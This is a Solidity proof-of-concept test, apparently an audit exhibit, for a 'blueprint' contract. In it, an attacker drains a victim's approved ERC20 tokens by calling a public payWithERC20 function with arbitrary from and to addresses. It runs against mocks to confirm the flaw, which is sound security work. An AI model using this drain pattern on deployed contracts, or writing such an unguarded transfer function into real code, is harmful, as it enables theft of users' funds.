// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin enables the payment token and sets a normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC4);

        // Normal setup: victim funds wallet and approves the protocol to charge fees.
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attack: payWithERC20 is public with arbitrary from/to, so anyone can
        // pull the victim's approved tokens straight to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
